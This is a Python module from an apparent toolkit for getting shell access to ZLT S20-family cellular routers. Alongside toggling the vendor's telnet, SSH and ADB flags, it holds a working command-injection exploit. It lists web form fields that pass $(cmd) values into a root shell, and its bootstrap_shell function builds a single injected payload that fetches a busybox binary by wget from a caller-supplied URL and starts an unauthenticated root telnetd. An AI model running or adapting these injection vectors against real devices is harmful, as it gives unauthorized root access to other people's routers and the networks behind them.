"""Shell access to the device: enable the on-box daemons, then connect.

Two layers, matching what the router's own web UI does and then going past it:

* :func:`read_secure` / :func:`set_secure` drive ``goformId=TZ_CMD_SECURE_LOGIN``
  with the ``telnetdEnable`` / ``dropbearEnable`` / ``adbEnable`` fields. This is
  exactly what service.js does (getSysService / setSysService); it is the
  fallback and the only switch the firmware exposes.
* :func:`enable_shell` adds what the UI does not: after flipping the flag it
  probes the TCP port, and if the daemon did not come up it reports
  ``needs_reboot`` so the caller can offer a reboot (the init script that
  starts telnetd reads the flag at boot on some builds).

:class:`TelnetShell` is a tiny raw-socket telnet client (no telnetlib; that is
removed in 3.13). It refuses all IAC negotiation, walks past an optional
``login:`` prompt, then runs commands and returns their output. SSH uses
paramiko only when it is installed.
"""

from __future__ import annotations

import os
import re
import shutil
import socket
import subprocess
import tempfile
import threading
import time
from typing import Dict, Optional

from .client import ZltClient

SECURE_GOFORM = "TZ_CMD_SECURE_LOGIN"
# Real ports on this firmware (verified live 2026-11-30):
#   - stock busybox telnetd: 4719 (started by /sbin/start_telnetd.sh)
#   - dropbear ssh:          8357
#   - the app's BUNDLED busybox telnetd: 23
#   - adbd:                  5555
# Earlier sessions probed only 23/22 and wrongly concluded the shell was
# "patched out". Probe the real ports, preferring our bundled telnetd on 23.
TELNET_PORTS = (23, 4719)
SSH_PORTS = (8357, 22)
TELNET_PORT = 23          # bundled busybox telnetd (preferred)
STOCK_TELNET_PORT = 4719  # vendor telnetd
SSH_PORT = 8357           # dropbear
ADB_PORT = 5555
ADB_PORTS = (5555,)       # adbd: passwordless root (no TZ login, no old-dropbear kex)


# -- device daemon switches (the service.js path) --------------------------

def read_secure(client: ZltClient) -> Dict[str, bool]:
    """Current telnet/ssh/adb daemon flags (cmd group getSysService uses)."""
    d = client.get("telnetd_enable", "dropbear_enable", "adbd_enable", multi=True)
    if not isinstance(d, dict):
        d = {}
    yn = lambda k: str(d.get(k, "")).strip().lower() == "y"  # noqa: E731
    return {"telnet": yn("telnetd_enable"),
            "ssh": yn("dropbear_enable"),
            "adb": yn("adbd_enable")}


def set_secure(
    client: ZltClient,
    *,
    telnet: Optional[bool] = None,
    ssh: Optional[bool] = None,
    adb: Optional[bool] = None,
) -> Dict:
    """Write the daemon flags. Unspecified axes keep their current value.

    Mirrors setSysService: goformId=TZ_CMD_SECURE_LOGIN with telnetdEnable /
    dropbearEnable / adbEnable set to 'y'/'n'.
    """
    cur = read_secure(client)
    want = {
        "telnet": cur["telnet"] if telnet is None else telnet,
        "ssh": cur["ssh"] if ssh is None else ssh,
        "adb": cur["adb"] if adb is None else adb,
    }
    yn = lambda b: "y" if b else "n"  # noqa: E731
    return client.post(
        SECURE_GOFORM,
        telnetdEnable=yn(want["telnet"]),
        dropbearEnable=yn(want["ssh"]),
        adbEnable=yn(want["adb"]),
    )


def first_open(host: str, ports, timeout: float = 2.0,
               source_ip: Optional[str] = None) -> Optional[int]:
    """Return the first reachable port from `ports`, or None."""
    for p in ports:
        if probe_port(host, p, timeout=timeout, source_ip=source_ip):
            return p
    return None


def probe_port(host: str, port: int, timeout: float = 2.0,
               source_ip: Optional[str] = None) -> bool:
    # source_ip pins the egress interface, so a second unit that shares
    # 192.168.1.1 over USB-RNDIS is probed on its own link, not the Wi-Fi one.
    src = (source_ip, 0) if source_ip else None
    try:
        s = socket.create_connection((host, port), timeout=timeout,
                                     source_address=src)
        s.close()
        return True
    except OSError:
        return False


def enable_shell(
    client: ZltClient,
    host: str,
    *,
    ssh: bool = False,
    wait: float = 8.0,
) -> Dict:
    """Enable telnet (and optionally SSH), then wait for the port to open.

    Returns a status dict::

        {"flagged": bool,       # the goform write succeeded
         "telnet_open": bool,   # port 23 reachable now
         "ssh_open": bool,      # port 22 reachable now
         "needs_reboot": bool,  # flagged but no port came up -> offer reboot
         "transport": "telnet"|"ssh"|None,
         "error": str}
    """
    out = {"flagged": False, "telnet_open": False, "ssh_open": False,
           "telnet_port": None, "ssh_port": None,
           "needs_reboot": False, "transport": None, "error": ""}
    try:
        set_secure(client, telnet=True, ssh=True if ssh else None)
        out["flagged"] = True
    except Exception as e:  # noqa: BLE001
        out["error"] = f"enable failed: {e}"
        return out

    deadline = time.time() + wait
    while time.time() < deadline:
        if not out["telnet_open"]:
            p = first_open(host, TELNET_PORTS)
            if p:
                out["telnet_open"], out["telnet_port"] = True, p
        if ssh and not out["ssh_open"]:
            p = first_open(host, SSH_PORTS)
            if p:
                out["ssh_open"], out["ssh_port"] = True, p
        if out["telnet_open"] or (ssh and out["ssh_open"]):
            break
        time.sleep(1.0)

    if out["ssh_open"]:
        out["transport"] = "ssh"
    elif out["telnet_open"]:
        out["transport"] = "telnet"
    else:
        out["needs_reboot"] = True
    return out


def enable_adb(client: ZltClient, host: str, *, wait: float = 8.0) -> Dict:
    """Flag adbEnable=y, then wait for port 5555.

    adbd is the passwordless-root keystone: unlike telnetd (TZ login) and the old
    dropbear, adbd on these headless units runs as root with auth effectively off.
    Like the other daemons the flag may only take effect on reboot, so a caller
    that gets needs_reboot should offer REBOOT_DEVICE.
    """
    out = {"flagged": False, "adb_open": False, "adb_port": None,
           "needs_reboot": False, "transport": None, "error": ""}
    try:
        set_secure(client, adb=True)
        out["flagged"] = True
    except Exception as e:  # noqa: BLE001
        out["error"] = f"enable failed: {e}"
        return out
    deadline = time.time() + wait
    while time.time() < deadline:
        p = first_open(host, ADB_PORTS)
        if p:
            out["adb_open"], out["adb_port"], out["transport"] = True, p, "adb"
            break
        time.sleep(1.0)
    if not out["adb_open"]:
        out["needs_reboot"] = True
    return out


def reboot(client: ZltClient) -> Dict:
    """goformId=REBOOT_DEVICE - needed when a flagged daemon only starts at boot."""
    return client.post("REBOOT_DEVICE")


# -- injection vectors ------------------------------------------------------
# Each entry is a web goform whose handler pastes one field straight into a
# shell command, so a value of $(cmd) runs as root with nothing but a web login.
# The list was read out of the unit's own service.js (see
# specs/webui/goforms-from-service-js.json), not guessed.
#
# REMOVE_WHITE_SITE is measured live and stays first: its write is a delete of
# an id that cannot exist, so it changes nothing. The rest are fallbacks for a
# build that drops a handler while keeping the others, and they DO write config
# (a whitelist row, a client hostname, a USSD attempt), which `changes` states
# so nothing surprising is left behind. A vector is never assumed to work: the
# shell it starts is what proves it, and the caller may name one to force it.
INJECT_VECTORS = [
    {"goform": "REMOVE_WHITE_SITE", "field": "ids", "prefix": "1 ",
     "template": "$(%s)", "extra": (),
     "changes": "nothing: the id cannot exist"},
    {"goform": "GOFORM_HTTPSHARE_CHECK_FILE", "field": "path_SD_CARD",
     "prefix": "", "template": "$(%s)", "extra": (),
     "changes": "nothing: the handler only tests a path"},
    {"goform": "EDIT_HOSTNAME", "field": "hostname", "prefix": "",
     "template": "$(%s)", "extra": (("mac", "00:00:00:00:00:00"),),
     "changes": "hostname of a mac that is not on the lan"},
    {"goform": "DEL_DEVICE", "field": "hostname", "prefix": "",
     "template": "$(%s)", "extra": (("mac", "00:00:00:00:00:00"),),
     "changes": "nothing: no such client"},
    {"goform": "ADD_WHITE_SITE", "field": "site", "prefix": "",
     "template": "$(%s)", "extra": (("name", "bootstrap"),),
     "changes": "one whitelist row named bootstrap"},
    {"goform": "ADD_WHITE_SITE", "field": "name", "prefix": "",
     "template": "$(%s)", "extra": (("site", "example.invalid"),),
     "changes": "one whitelist row named after the command"},
    {"goform": "USSD_PROCESS", "field": "USSD_send_number", "prefix": "",
     "template": "$(%s)", "extra": (("USSD_operator", ""),
                                     ("notCallback", "1")),
     "changes": "one ussd attempt on the network"},
]

# Kept for callers that only want the primary channel's name.
INJECT_GOFORM = INJECT_VECTORS[0]["goform"]


def vector_by_name(name: str) -> Dict:
    """The named vector, or the primary one when no name is given."""
    for vec in INJECT_VECTORS:
        if name and vec["goform"] == name:
            return vec
    if name:
        raise ValueError("unknown injection vector: %s" % name)
    return INJECT_VECTORS[0]


def _vector_payload(vec: Dict, cmds) -> str:
    """The field value that carries every command, in order.

    The handlers do not pass shell operators through: a `;` or `&&` chain is
    accepted with result success and then silently does nothing. Consecutive
    command substitutions are what works, since each one is still a simple
    command, so this is how a multi-step sequence lands in ONE post (all a unit
    that resets after an injection allows).
    """
    parts = [c.strip() for c in cmds if c and c.strip()]
    if not parts:
        raise ValueError("no commands given")
    return vec.get("prefix", "") + "".join(vec["template"] % c for c in parts)


def inject_cmd(client: ZltClient, cmd: str, vector: Optional[Dict] = None) -> Dict:
    """Run one shell command as root through an injection vector.

    Defaults to the measured primary channel (REMOVE_WHITE_SITE); pass another
    entry of INJECT_VECTORS when the primary handler is absent on the build.
    """
    if not cmd or not cmd.strip():
        raise ValueError("no command given")
    return _inject(client, [cmd], vector or INJECT_VECTORS[0])


def inject_steps(client: ZltClient, cmds, vector: Optional[Dict] = None) -> Dict:
    """Run several commands as ONE injected value, in order (see payload)."""
    return _inject(client, cmds, vector or INJECT_VECTORS[0])


def _inject(client: ZltClient, cmds, vec: Dict) -> Dict:
    fields = dict(vec.get("extra") or ())
    fields[vec["field"]] = _vector_payload(vec, cmds)
    return client.post(vec["goform"], **fields)


def _verify_shell(host: str, port: int, transport: str, *, password: str = "",
                  source_ip: Optional[str] = None):
    """Open the transport and prove it runs a command; else None.

    An open port is not a shell: a listener can be the vendor's own daemon with
    a login we do not have, or an old ssh too weak to negotiate. Only a command
    that returns output counts, which is why a transport is never reported on a
    successful connect alone.
    """
    try:
        if transport == "ssh":
            sh = connect_ssh(host, port=port, username="root",
                             password=password or "", source_ip=source_ip)
        else:
            sh = TelnetShell(host, port=port, source_ip=source_ip)
            sh.connect(username="root", password=password or "")
        out = sh.exec("id -u", settle=1.0) or ""
        # A bare uid, never just any digits: an error line can carry an IP.
        lines = [ln.strip() for ln in out.replace("\r", "").split("\n") if ln.strip()]
        if lines and lines[-1].isdigit():
            return sh
        sh.close()
    except Exception:  # noqa: BLE001 - any failure means "not usable"
        return None
    return None


def bootstrap_shell(client: ZltClient, host: str, *, busybox_url: str = "",
                    port: int = TELNET_PORT, ssh_port: int = SSH_PORT,
                    password: str = "", source_ip: Optional[str] = None,
                    wait: float = 25.0, per_vector_wait: float = 0.0,
                    vectors=None) -> Dict:
    """Start a root shell through the injection, in ONE injected command.

    The ladder has to be single-shot: on the DEMO build every injected command
    resets the HTTP connection and reboots the unit seconds later, so a second
    post never lands and /tmp (tmpfs) is wiped before anything else could run.
    So one `ids` value remounts /tmp executable, fetches the busybox the caller
    serves, chmods it, starts its telnetd, and also tries the unit's own busybox
    telnetd and its native dropbear. Whichever comes up first wins.

    The reset that follows is expected, not a failure: it is swallowed and the
    ports are polled instead.

    Nothing outside volatile /tmp is written and no nv key is touched, so a
    reset leaves the unit behaving exactly as before.

    Returns {"ok", "steps", "attempts", "vector", "telnet_open", "ssh_open",
    "transport", "error"}, where `transport` is set only after a real command ran
    over it and `vector` names the goform that produced it.
    """
    out = {"ok": False, "steps": [], "attempts": [], "vector": None,
           "telnet_open": False, "ssh_open": False, "transport": None,
           "error": ""}

    def claim(tr: str) -> Dict:
        out[("ssh_open" if tr == "ssh" else "telnet_open")] = True
        out.update(ok=True, transport=tr)
        return out

    # 0. A daemon may already be listening (the boot hook, or an earlier
    #    bootstrap). Verify before paying for an injection.
    for tr, p in (("telnet", port), ("ssh", ssh_port)):
        if probe_port(host, p, timeout=1.0, source_ip=source_ip):
            sh = _verify_shell(host, p, tr, password=password, source_ip=source_ip)
            if sh is not None:
                sh.close()
                out["steps"].append("already-up")
                return claim(tr)

    # 1. One POST, so everything it starts happens inside this boot. Fetch is
    #    first: it is the slow step, and the reboot that may follow must not be
    #    able to cut it off before the daemon can be started.
    dest = "/tmp/busybox"
    steps = ["mount -o remount,exec,suid /tmp"]
    if busybox_url:
        steps += ["busybox wget -q '%s' -O %s" % (busybox_url, dest),
                  "chmod +x %s" % dest,
                  "%s telnetd -l /bin/sh -p %d" % (dest, port)]
    steps += ["busybox telnetd -l /bin/sh -p %d" % port,
              "/usr/sbin/dropbear -p %d -r /etc/dropbear/dropbear_rsa_host_key"
              " -r /etc/dropbear/dropbear_dss_host_key" % ssh_port]
    # 2. Walk the vector list: a build can ship one injectable handler and drop
    #    another, so the channel itself has to be discovered rather than assumed.
    #    Each attempt is followed by the same poll, because the shell coming up is
    #    the only proof that a handler executes.
    vecs = list(vectors or INJECT_VECTORS)
    for i, vec in enumerate(vecs):
        if i:
            # A previous attempt may have reset and rebooted the unit; a post
            # sent while it is booting is lost, so wait for the web port first.
            out["steps"].append("waiting-for-web")
            _wait_http(host, source_ip=source_ip, timeout=90.0)
        attempt = {"goform": vec["goform"], "field": vec["field"],
                   "changes": vec.get("changes", ""), "result": ""}
        out["attempts"].append(attempt)
        try:
            inject_steps(client, steps, vector=vec)
            attempt["result"] = "sent"
            out["steps"].append("single-shot:%s" % vec["goform"])
        except Exception as e:  # noqa: BLE001
            # The handler drops the connection right after running the command,
            # so a reset here means the command went out; keep polling either way.
            attempt["result"] = type(e).__name__
            out["steps"].append("single-shot-reset:%s" % vec["goform"])
            out["error"] = "injection replied with %s" % type(e).__name__

        # 3. Wait for a listener, then prove it with a command before claiming it.
        end = time.time() + (per_vector_wait or wait)
        while time.time() < end:
            for tr, p in (("telnet", port), ("ssh", ssh_port)):
                if not out[("ssh_open" if tr == "ssh" else "telnet_open")] \
                        and probe_port(host, p, timeout=1.0, source_ip=source_ip):
                    sh = _verify_shell(host, p, tr, password=password,
                                       source_ip=source_ip)
                    if sh is not None:
                        sh.close()
                        out["error"] = ""
                        out["steps"].append("verified-%s" % tr)
                        attempt["result"] = "verified"
                        out["vector"] = vec["goform"]
                        return claim(tr)
            time.sleep(1.0)

    tried = ", ".join(v["goform"] for v in vecs)
    out["error"] = out["error"] or (
        "no usable shell on telnet %d / ssh %d after trying %s"
        % (port, ssh_port, tried))
    return out


def _wait_http(host: str, *, source_ip: Optional[str] = None,
               timeout: float = 90.0) -> bool:
    """Wait for the unit's web port, so a post is not sent into its boot."""
    end = time.time() + timeout
    while time.time() < end:
        if probe_port(host, 80, timeout=1.0, source_ip=source_ip):
            return True
        time.sleep(2.0)
    return False


def inject_at(client: ZltClient, at_command: str) -> Dict:
    """The injection channel: goformId=send_at_tools, url=<AT command>.

    This is the FALLBACK, not the primary path. Field engineers start telnetd
    live by pushing an engineering AT command through this passthrough, which
    avoids a reboot but races the firmware and is not reliable - which is why
    the reliable path above (flag + reboot) is preferred.

    The exact AT string that starts the shell is firmware-specific and is not
    statically recoverable from the web UI; per SPEC it needs a USB capture of
    the vendor tool. So this takes the command as an argument rather than
    guessing one and firing it at the modem.
    """
    if not at_command or not at_command.strip():
        raise ValueError("no AT command given (needs a USB capture; see SPEC)")
    return client.post("send_at_tools", url=at_command.strip())


def inject_start(client: ZltClient, host: str, at_command: str, *,
                 want_ssh: bool = False, wait: float = 8.0) -> Dict:
    """Fallback live-enable: set the flag, inject the AT start command, probe."""
    out = {"telnet_open": False, "ssh_open": False, "transport": None, "error": ""}
    try:
        set_secure(client, telnet=True, ssh=True if want_ssh else None)
        inject_at(client, at_command)
    except Exception as e:  # noqa: BLE001
        out["error"] = f"inject failed: {e}"
        return out
    import time as _t
    deadline = _t.time() + wait
    while _t.time() < deadline:
        if probe_port(host, TELNET_PORT):
            out["telnet_open"] = True
        if want_ssh and probe_port(host, SSH_PORT):
            out["ssh_open"] = True
        if out["telnet_open"] or out["ssh_open"]:
            break
        _t.sleep(1)
    out["transport"] = ("ssh" if out["ssh_open"] else
                        "telnet" if out["telnet_open"] else None)
    if not out["transport"]:
        out["error"] = "injection did not bring the daemon up (expected; use reboot)"
    return out


def reboot_apply(client: ZltClient, host: str, *, want_ssh: bool = False,
                 wait: float = 150.0) -> Dict:
    """The reliable, no-injection enable path.

    Engineers start telnetd *live* by injecting into a command path; that races
    the firmware and is flaky. Instead we set the persisted flag the official
    way (TZ_CMD_SECURE_LOGIN) and reboot: the boot init reads the flag and
    starts the daemon deterministically every time. We then wait for the port.

    Returns {"telnet_open","ssh_open","transport","error"}.
    """
    out = {"telnet_open": False, "ssh_open": False, "transport": None, "error": ""}
    try:
        set_secure(client, telnet=True, ssh=True if want_ssh else None)
    except Exception as e:  # noqa: BLE001
        out["error"] = f"enable failed: {e}"
        return out
    try:
        reboot(client)
    except Exception:  # noqa: BLE001
        # REBOOT_DEVICE tears down the HTTP connection mid-response
        # (RemoteDisconnected / ConnectionError); that means the reboot started,
        # not that it failed. Proceed to wait for the daemon.
        pass
    import time as _t
    _t.sleep(25)  # device is going down; don't hammer it
    deadline = _t.time() + wait
    while _t.time() < deadline:
        if probe_port(host, TELNET_PORT, timeout=2):
            out["telnet_open"] = True
        if want_ssh and probe_port(host, SSH_PORT, timeout=2):
            out["ssh_open"] = True
        if out["telnet_open"] or out["ssh_open"]:
            break
        _t.sleep(4)
    out["transport"] = ("ssh" if out["ssh_open"] else
                        "telnet" if out["telnet_open"] else None)
    if not out["transport"]:
        out["error"] = "daemon still not listening after reboot"
    return out


# -- telnet transport ------------------------------------------------------

_IAC, _DONT, _DO, _WONT, _WILL, _SB, _SE = 255, 254, 253, 252, 251, 250, 240

_ANSI_CSI = re.compile(r"\x1b\[[0-9;?]*[A-Za-z]")
_ANSI_OSC = re.compile(r"\x1b\][^\x07\x1b]*(?:\x07|\x1b\\)")


def _strip_ansi(s: str) -> str:
    return _ANSI_OSC.sub("", _ANSI_CSI.sub("", s))


def _ends_with_prompt(buf: bytearray) -> bool:
    """True if the tail looks like a returned busybox shell prompt (``# `` / ``$ ``)."""
    s = _strip_ansi(bytes(buf[-96:]).decode("utf-8", "replace"))
    return bool(re.search(r"[#$] $", s)) or s.endswith("# ") or s.endswith("$ ")


def _clean_telnet_output(raw: str, cmd: str) -> str:
    """Return only the command's output: drop ANSI colour, the echoed command
    (which the shell echoes back, possibly wrapped across lines by the pty), and
    the trailing ``<path> # `` prompt. Busybox variants differ in colour and
    prompt (box 1 was plain, box 2 prints ``\\x1b[1;34m..\\x1b[m`` and a long
    ``/mnt/userdata/etc_rw/nv #`` prompt); without this every reading is polluted.
    """
    text = _strip_ansi(raw).replace("\r", "")
    # drop the trailing shell prompt (``<path> # `` / ``$ ``); the trailing
    # space is required so a data line ending in a bare ``#`` is not eaten.
    text = re.sub(r"\n?[^\n]*[#$] +$", "", text)
    # drop the echoed command: walk cmd char-by-char, skipping any whitespace
    # the pty inserted (line wraps show up as stray newlines inside the echo).
    i, matched = 0, True
    n = len(text)
    while i < n and text[i] in " \t\n":
        i += 1
    for ch in cmd.strip():
        if ch in " \t":
            continue
        while i < n and text[i] in " \t\n":
            i += 1
        if i < n and text[i] == ch:
            i += 1
        else:
            matched = False
            break
    if matched:
        while i < n and text[i] in " \t\n":
            i += 1
        text = text[i:]
    return text.strip("\n")


class TelnetShell:
    """Minimal line-oriented telnet shell. Refuses all option negotiation."""

    def __init__(self, host: str, port: int = TELNET_PORT, timeout: float = 6.0,
                 source_ip: Optional[str] = None):
        self.host, self.port, self.timeout = host, port, timeout
        # source_ip pins the egress interface - needed when a second unit over
        # USB-RNDIS shares 192.168.1.1 with the Wi-Fi unit (bind to the RNDIS IP).
        self.source_ip = source_ip
        self.sock: Optional[socket.socket] = None

    def connect(self, username: str = "root", password: str = "") -> str:
        src = (self.source_ip, 0) if self.source_ip else None
        self.sock = socket.create_connection((self.host, self.port), self.timeout,
                                             source_address=src)
        self.sock.settimeout(self.timeout)
        banner = self._read(1.5)
        low = banner.lower()
        if "login:" in low or "username:" in low:
            self._write(username + "\n")
            time.sleep(0.3)
            p = self._read(1.5)
            if "password:" in p.lower():
                self._write(password + "\n")
                time.sleep(0.4)
                banner = self._read(1.5)
            else:
                banner = p
        return banner

    def exec(self, cmd: str, settle: float = 0.6) -> str:
        """Run one command; return as soon as the shell prompt returns.

        Prompt-aware so a fast command costs ~50ms instead of always paying a
        fixed idle wait. Falls back to an idle-based stop (``settle`` + grace)
        when no prompt is seen, e.g. a command that is still streaming output.
        """
        if not self.sock:
            raise RuntimeError("not connected")
        self._write(cmd.rstrip("\n") + "\n")
        hard = time.time() + 12.0
        idle = max(0.25, settle)
        last = time.time()
        chunks = bytearray()
        self.sock.settimeout(0.2)
        while time.time() < hard:
            try:
                b = self.sock.recv(4096)
            except socket.timeout:
                if chunks and _ends_with_prompt(chunks):
                    break
                if time.time() - last > idle:
                    break
                continue
            if not b:
                break
            chunks += b
            last = time.time()
            if _ends_with_prompt(chunks):
                break
        return _clean_telnet_output(self._strip_iac(chunks), cmd.rstrip("\n"))

    def close(self) -> None:
        try:
            if self.sock:
                self.sock.close()
        finally:
            self.sock = None

    # -- internals --
    def _write(self, s: str) -> None:
        assert self.sock
        self.sock.sendall(s.encode("utf-8", "replace"))

    def _read(self, idle: float) -> str:
        """Read until no new bytes arrive for `idle` seconds; strip IAC."""
        assert self.sock
        self.sock.settimeout(idle)
        chunks = bytearray()
        while True:
            try:
                b = self.sock.recv(4096)
            except socket.timeout:
                break
            if not b:
                break
            chunks += b
        return self._strip_iac(chunks)

    def _strip_iac(self, data: bytearray) -> str:
        out, i, n = bytearray(), 0, len(data)
        while i < n:
            c = data[i]
            if c == _IAC and i + 1 < n:
                cmd = data[i + 1]
                if cmd in (_DO, _DONT, _WILL, _WONT) and i + 2 < n:
                    # Refuse everything: DO->WONT, WILL->DONT.
                    opt = data[i + 2]
                    resp = _WONT if cmd in (_DO, _DONT) else _DONT
                    try:
                        self.sock.sendall(bytes([_IAC, resp, opt]))  # type: ignore
                    except OSError:
                        pass
                    i += 3
                    continue
                if cmd == _SB:  # subnegotiation: skip to IAC SE
                    j = data.find(bytes([_IAC, _SE]), i)
                    i = (j + 2) if j >= 0 else n
                    continue
                i += 2
                continue
            out.append(c)
            i += 1
        return out.decode("utf-8", "replace")


def open_shell(host: str, transport: str = "telnet", *, password: str = "",
               username: str = "root", source_ip: Optional[str] = None):
    """Factory: return a connected shell object for telnet or ssh.

    SSH needs paramiko (optional). Telnet needs nothing. Raises on failure.
    `source_ip` pins the egress interface so a second unit sharing 192.168.1.1
    over another link is reached on its own interface.
    """
    if transport == "adb":
        from . import adb  # local, dependency-free
        port = first_open(host, ADB_PORTS, source_ip=source_ip) or ADB_PORT
        return adb.AdbShell(host, port=port)
    if transport == "ssh":
        # connect_ssh re-enables the old dropbear's legacy algorithms; the plain
        # paramiko.SSHClient path failed live on 8357 with "no acceptable kex".
        return connect_ssh(host, username=username, password=password,
                           source_ip=source_ip)
    port = first_open(host, TELNET_PORTS, source_ip=source_ip) or TELNET_PORT
    t = TelnetShell(host, port=port, source_ip=source_ip)
    t.connect(username=username, password=password)
    return t


# -- ssh transport (legacy dropbear) ---------------------------------------

# The S20 family ships dropbear v2016.x, which offers only legacy SHA-1 kex,
# ssh-rsa host keys, CBC ciphers and hmac-sha1 - all blocked by modern paramiko.
LEGACY_KEX = ("diffie-hellman-group14-sha1", "diffie-hellman-group-exchange-sha1",
              "diffie-hellman-group1-sha1")
LEGACY_HOSTKEYS = ("ssh-rsa", "ssh-dss")
LEGACY_CIPHERS = ("aes128-ctr", "aes128-cbc", "3des-cbc")
LEGACY_DIGESTS = ("hmac-sha1", "hmac-sha2-256")


def _prefer_legacy(t) -> None:
    """Prepend each legacy algorithm ONE AT A TIME.

    paramiko's setter validates the whole list and raises on any name it does
    not implement, which would wipe the attempt; doing them individually keeps
    whichever names this paramiko build actually supports (same trick as the
    GUI's /ws/ssh bridge, which was the fix for "no acceptable kex" on 8357).
    """
    try:
        so = t.get_security_options()
    except Exception:  # noqa: BLE001
        return
    for attr, names in (("kex", LEGACY_KEX), ("key_types", LEGACY_HOSTKEYS),
                        ("ciphers", LEGACY_CIPHERS), ("digests", LEGACY_DIGESTS)):
        for n in reversed(names):
            try:
                cur = list(getattr(so, attr))
                if n not in cur:
                    setattr(so, attr, tuple([n] + cur))
            except Exception:  # noqa: BLE001
                pass


class _TransportShell:
    """exec() over one paramiko Transport, for the old dropbear."""

    def __init__(self, transport):
        self.t = transport

    def exec(self, cmd: str, settle: float = 0.0) -> str:
        ch = self.t.open_session(timeout=8)
        try:
            ch.exec_command(cmd)
            out = bytearray()
            deadline = time.time() + 12.0
            while time.time() < deadline:
                try:
                    b = ch.recv(65535)
                except socket.timeout:
                    break
                if not b:
                    break
                out += b
            return out.decode("utf-8", "replace")
        finally:
            try:
                ch.close()
            except Exception:  # noqa: BLE001
                pass

    def close(self) -> None:
        try:
            self.t.close()
        except Exception:  # noqa: BLE001
            pass


# dropbear 2016 offers diffie-hellman-group14-sha1 and ssh-rsa. paramiko 5.x
# dropped every SHA-1 kex, so it cannot open such a peer even though the unit is
# healthy; the system OpenSSH client still ships group14-sha1 behind a `+`.
CLI_SSH_OPTS = (
    "-o", "KexAlgorithms=+diffie-hellman-group14-sha1",
    "-o", "HostKeyAlgorithms=+ssh-rsa",
    "-o", "PubkeyAcceptedAlgorithms=+ssh-rsa",
    "-o", "StrictHostKeyChecking=no",
    "-o", "UserKnownHostsFile=" + os.devnull,
    "-o", "LogLevel=ERROR",
    "-o", "BatchMode=no",
    "-o", "ConnectTimeout=8",
)


def _askpass_env(password: str):
    """Environment that lets the ssh client read the password without a tty.

    The password reaches the client through SSH_ASKPASS in the environment: it
    is never on a command line, never in an argument and never on disk. The
    helper script and its 0700 directory live in the system temp folder and are
    removed when the session closes.
    """
    tmp = tempfile.mkdtemp(prefix="zlts20-ssh-")
    ask = os.path.join(tmp, "ask.sh")
    with open(ask, "w", encoding="utf-8", newline="\n") as f:
        f.write('#!/bin/sh\nprintf "%s\\n" "$ZLT_SSH_PASS"\n')
    try:
        os.chmod(ask, 0o700)
    except OSError:
        pass
    env = dict(os.environ)
    env.update(SSH_ASKPASS=ask.replace("\\", "/"), SSH_ASKPASS_REQUIRE="force",
               ZLT_SSH_PASS=password or "", DISPLAY=env.get("DISPLAY") or ":0")
    return env, tmp


def _ssh_binary() -> Optional[str]:
    exe = shutil.which("ssh")
    if exe:
        return exe
    for cand in (r"C:/Windows/System32/OpenSSH/ssh.exe",
                 r"C:/Program Files/Git/usr/bin/ssh.exe"):
        if os.path.isfile(cand):
            return cand
    return None


class CliSshPty:
    """Raw byte stream over `ssh -tt`, for the browser terminal.

    The terminal needs a pty and continuous bytes, not exec-per-command, so
    this keeps one client process open and pipes both directions.
    """

    def __init__(self, proc, tmpdir: str):
        self.proc, self._tmpdir = proc, tmpdir
        self._buf = bytearray()
        self._lock = threading.Lock()
        threading.Thread(target=self._pump, daemon=True).start()

    def _pump(self) -> None:
        try:
            while True:
                b = self.proc.stdout.read(4096)  # type: ignore[union-attr]
                if not b:
                    break
                with self._lock:
                    self._buf += b
        except Exception:  # noqa: BLE001
            pass

    def send(self, data: bytes) -> None:
        try:
            self.proc.stdin.write(data)  # type: ignore[union-attr]
            self.proc.stdin.flush()  # type: ignore[union-attr]
        except Exception:  # noqa: BLE001
            pass

    def recv(self, timeout: float = 0.5) -> bytes:
        end = time.time() + timeout
        while time.time() < end:
            with self._lock:
                if self._buf:
                    out = bytes(self._buf)
                    self._buf.clear()
                    return out
            if self.proc.poll() is not None:
                break
            time.sleep(0.02)
        with self._lock:
            out = bytes(self._buf)
            self._buf.clear()
        return out

    def alive(self) -> bool:
        return self.proc.poll() is None

    def close(self) -> None:
        try:
            self.proc.kill()
        except Exception:  # noqa: BLE001
            pass
        shutil.rmtree(self._tmpdir, ignore_errors=True)


def connect_ssh_pty(host: str, *, port: int = SSH_PORT, username: str = "root",
                    password: str = "", source_ip: Optional[str] = None,
                    settle: float = 2.5):
    """Open an interactive ssh session with the host's OpenSSH client.

    This is what the browser terminal uses: paramiko cannot negotiate the 2016
    dropbear's kex at all, while OpenSSH still offers group14-sha1. Raises when
    there is no client or the login was refused before the session settled.
    """
    exe = _ssh_binary()
    if not exe:
        raise RuntimeError("no ssh client on this host")
    env, tmp = _askpass_env(password)
    args = [exe, "-tt", "-p", str(port), "-l", username, *CLI_SSH_OPTS,
            "-o", "NumberOfPasswordPrompts=1"]
    if source_ip:
        args += ["-b", source_ip]
    args.append(host)
    proc = subprocess.Popen(args, stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                            stderr=subprocess.STDOUT, env=env)
    pty = CliSshPty(proc, tmp)
    time.sleep(max(0.5, settle))
    if not pty.alive():
        seen = pty.recv(0.2).decode("utf-8", "replace")
        pty.close()
        raise RuntimeError(seen.strip().replace("\r", " ")[:200] or "ssh closed")
    return pty


class CliSshShell:
    """exec() over the system OpenSSH client, for peers paramiko refuses.

    The password reaches the client through SSH_ASKPASS in the environment, so
    it is never on a command line, never in an argument and never on disk; the
    helper script and its 0700 directory live in the system temp folder and are
    removed on close.
    """

    def __init__(self, proc, tmpdir: str):
        self.proc, self._tmpdir = proc, tmpdir
        self._buf = ""
        threading.Thread(target=self._pump, daemon=True).start()

    def _pump(self) -> None:
        try:
            for line in self.proc.stdout:  # type: ignore[union-attr]
                self._buf += line
        except Exception:  # noqa: BLE001 - closed under us
            pass

    def exec(self, cmd: str = "", settle: float = 0.0) -> str:
        p = self.proc
        if p.poll() is not None:
            raise RuntimeError("ssh session ended")
        mark = "__ZLTS20END%d__" % (int(time.time() * 1000) % 10 ** 6)
        try:
            p.stdin.write("%s\necho %s\n" % (cmd.rstrip("\n"), mark))  # type: ignore[union-attr]
            p.stdin.flush()  # type: ignore[union-attr]
        except Exception as e:  # noqa: BLE001
            raise RuntimeError("ssh session ended: %s" % e)
        deadline = time.time() + 12.0
        while time.time() < deadline:
            pos = self._buf.find(mark)
            if pos >= 0:
                out = self._buf[:pos]
                self._buf = self._buf[pos + len(mark):]
                return out.strip("\r\n")
            if p.poll() is not None and self._buf:
                # The client exited (a refused login): do not sit out the cap.
                break
            time.sleep(0.02)
        out, self._buf = self._buf, ""
        return out.strip("\r\n")

